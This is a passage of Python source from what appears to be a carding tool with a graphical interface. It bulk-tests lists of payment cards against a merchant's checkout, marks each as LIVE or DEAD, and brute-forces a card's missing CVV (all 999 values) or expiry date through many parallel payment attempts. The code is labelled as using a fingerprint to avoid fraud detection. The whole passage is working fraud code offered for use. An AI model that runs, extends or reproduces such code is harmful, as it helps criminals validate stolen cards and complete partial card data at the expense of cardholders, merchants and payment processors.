        for done, c in enumerate(cards, 1):
            if stop_flag and stop_flag.is_set(): break
            tok, state = resubmit_token(state)
            if not tok:
                self._write(f"  Session expired, rebuilding...")
                state = setup_checkout_session(f'https://{site}')
                if state: tok, state = resubmit_token(state)
                if not tok:
                    self._write(f"  [{done}/{total}] SKIP (no token)")
                    continue
            if pay_price is None:
                pay_price = _get_cpp_price(tok) or price
                self._write(f"  Price: {pay_price} TL")
            try:
                res = check_card(tok, c[0], c[1], c[2], c[3], pay_price)
                line = f"{c[0]}|{c[1]}|{c[2]}|{c[3]} -> {res}"
                results.append(line)
                self._write(f"  [{done}/{total}] {line}")
            except Exception as e:
                self._write(f"  [{done}/{total}] ERROR: {e}")
            self._update_progress(done / total)
            live = sum(1 for r in results if '-> LIVE' in r)
            self._update_counter(f"[{done}/{total}] LIVE: {live}")

        if state:
            self._session_cache[site] = {'state': state, 'price': pay_price}
        with open(outpath, 'w') as f:
            for r in results: f.write(r + '\n')
        live = sum(1 for r in results if '-> LIVE' in r)
        self._write(f"\nDone. {live} LIVE / {total}. Saved to cgrresults.txt")
        self._update_counter(f"Done. {live} LIVE / {total}")

    # --- SINGLE CHECK ---
    def _single_check(self, check_card, token, price, raw):
        c = format_card(raw)
        if not c:
            self.log.log("Invalid format. Use cc|mm|yy|cvv")
            return
        self.log.log(f"Checking {c[0][:6]}****...")
        try:
            res = check_card(token, c[0], c[1], c[2], c[3], price)
            self._write(f"{c[0]}|{c[1]}|{c[2]}|{c[3]} -> {res}")
        except Exception as e:
            self._write(f"ERROR: {e}")

    # --- CVV VALIDATION (fraud-safe with fingerprint) ---
    def _validate_cvv(self, pool, raw, threads, stop_flag):
        parts = raw.replace(' ', '').split('|')
        if len(parts) < 3 or len(parts[0]) < 13:
            self.log.log("Enter cc|mm|yy in the CVV validation field.")
            return
        card, mm, yy = parts[0], parts[1], parts[2]
        if len(mm) == 1: mm = '0' + mm
        if len(yy) == 4: yy = yy[2:]

        cvv_list = list(range(1, 1000))
        random.shuffle(cvv_list)
        found = []
        capacity = pool.size() * pool._max_uses
        BATCH = 50
        self._write(f"CVV scan: {card[:6]}****|{mm}|{yy} | {pool.size()} tokens x {pool._max_uses} uses = ~{capacity} capacity")
        self.log.log(f"CVV scan starting (999 combos, {pool.size()} tokens)...")

        def _test(cvv_int):
            cvv = f'{cvv_int:03d}'
            tp = pool.get_next()
            if not tp: return cvv, 'error', 'pool_exhausted'
            token, price = tp
            p = price if price else 1.0
            s, code, err = _pay_with_fingerprint(token, p, card, mm, yy, cvv)
            if s != 'success' and 'paidprice' in (err or '').lower():
                real_p = _get_cpp_price(token)
                if real_p and real_p != p:
                    s, code, err = _pay_with_fingerprint(token, real_p, card, mm, yy, cvv)
            return cvv, s, err

        done = 0
        errors = 0
        declined = 0
        for batch_start in range(0, len(cvv_list), BATCH):
            if stop_flag and stop_flag.is_set(): break
            if found: break
            batch = cvv_list[batch_start:batch_start + BATCH]
            with ThreadPoolExecutor(max_workers=BATCH) as executor:
                futs = {executor.submit(_test, i): i for i in batch}
                for fut in as_completed(futs):
                    if stop_flag and stop_flag.is_set(): break
                    done += 1
                    try:
                        cvv, s, err = fut.result()
                        err_l = err.lower() if err else ''
                        if any(kw in err_l for kw in _FRAUD_KW):
                            declined += 1
                            self._write(f"  [DEAD] {card[-4:]}|{mm}/{yy}|{cvv} | FRAUD")
                        elif s == 'success' or any(kw in err_l for kw in _LIVE_KW):
                            found.append(cvv)
                            self._write(f"  [LIVE] {card[-4:]}|{mm}/{yy}|{cvv} | {err[:60]}")
                            self.log.log(f"LIVE CVV: {cvv}")
                            stop_flag.set()
                            break
                        elif s == 'error':
                            errors += 1
                            self._write(f"  [ERR ] {card[-4:]}|{mm}/{yy}|{cvv} | {err[:60]}")
                        else:
                            declined += 1
                            self._write(f"  [DEAD] {card[-4:]}|{mm}/{yy}|{cvv} | {err[:60]}")
                    except: errors += 1
                    self._update_counter(f"CVV: {done}/999 | LIVE: {len(found)} | DEAD: {declined} | ERR: {errors}")
                    self._update_progress(done / 999)
            if not found and not (stop_flag and stop_flag.is_set()):
                time.sleep(0.5)

        if found:
            self._write(f"\nLIVE CVV: {found[0]} for {card[:6]}****|{mm}|{yy}")
        else:
            self._write(f"\nNo valid CVV in {done} attempts ({errors} errors).")
        self._update_counter(f"CVV done. {len(found)} LIVE / {declined} DEAD / {errors} ERR")

    # --- MM/YY VALIDATION (fraud-safe with fingerprint) ---
    def _validate_mmyy(self, pool, raw, threads, stop_flag):
        card = raw.replace(' ', '')
        if len(card) < 13:
            self.log.log("Enter card number in the MM/YY validation field.")
            return

        combos = [(f'{m:02d}', f'{y:02d}') for y in range(26, 38) for m in range(1, 13)]
        random.shuffle(combos)
        found = []
        capacity = pool.size() * pool._max_uses
        total = len(combos)
        BATCH = 50
        self._write(f"MM/YY scan: {card[:6]}**** | {pool.size()} tokens x {pool._max_uses} uses = ~{capacity} capacity")
        self.log.log(f"MM/YY scan starting ({total} combos, {pool.size()} tokens)...")

        def _test(mm, yy):
            cvv = f'{random.randint(1,999):03d}'
            tp = pool.get_next()
            if not tp: return mm, yy, 'error', 'pool_exhausted'
            token, price = tp
            p = price if price else 1.0
            s, code, err = _pay_with_fingerprint(token, p, card, mm, yy, cvv)
            if s != 'success' and 'paidprice' in (err or '').lower():
                real_p = _get_cpp_price(token)
                if real_p and real_p != p:
                    s, code, err = _pay_with_fingerprint(token, real_p, card, mm, yy, cvv)
            return mm, yy, s, err

        done = 0
        errors = 0
        declined = 0
        for batch_start in range(0, len(combos), BATCH):
            if stop_flag and stop_flag.is_set(): break
            batch = combos[batch_start:batch_start + BATCH]
            with ThreadPoolExecutor(max_workers=BATCH) as executor:
                futs = {executor.submit(_test, m, y): (m, y) for m, y in batch}
                for fut in as_completed(futs):
                    if stop_flag and stop_flag.is_set(): break
                    done += 1
                    try:
                        mm, yy, s, err = fut.result()
                        err_l = err.lower() if err else ''
                        if any(kw in err_l for kw in _FRAUD_KW):
                            declined += 1
                            self._write(f"  [DEAD] {card[-4:]}|{mm}/{yy} | FRAUD")
                        elif s == 'success' or any(kw in err_l for kw in _LIVE_KW):
                            found.append(f'{mm}/{yy}')
                            self._write(f"  [LIVE] {card[-4:]}|{mm}/{yy} | {err[:60]}")
                            self.log.log(f"LIVE MM/YY: {mm}/{yy}")
                        elif s == 'error':
                            errors += 1
                            self._write(f"  [ERR ] {card[-4:]}|{mm}/{yy} | {err[:60]}")
                        else:
                            declined += 1
                            self._write(f"  [DEAD] {card[-4:]}|{mm}/{yy} | {err[:60]}")
                    except: errors += 1
                    self._update_counter(f"MM/YY: {done}/{total} | LIVE: {len(found)} | DEAD: {declined} | ERR: {errors}")
                    self._update_progress(done / total)
            if not (stop_flag and stop_flag.is_set()):
                time.sleep(0.5)

        if found:
            self._write(f"\nValid MM/YY: {', '.join(found)}")
        else:
            self._write(f"\nNo valid MM/YY in {done} combos ({errors} errors).")
        self._update_counter(f"MM/YY done. {len(found)} LIVE / {declined} DEAD / {errors} ERR")
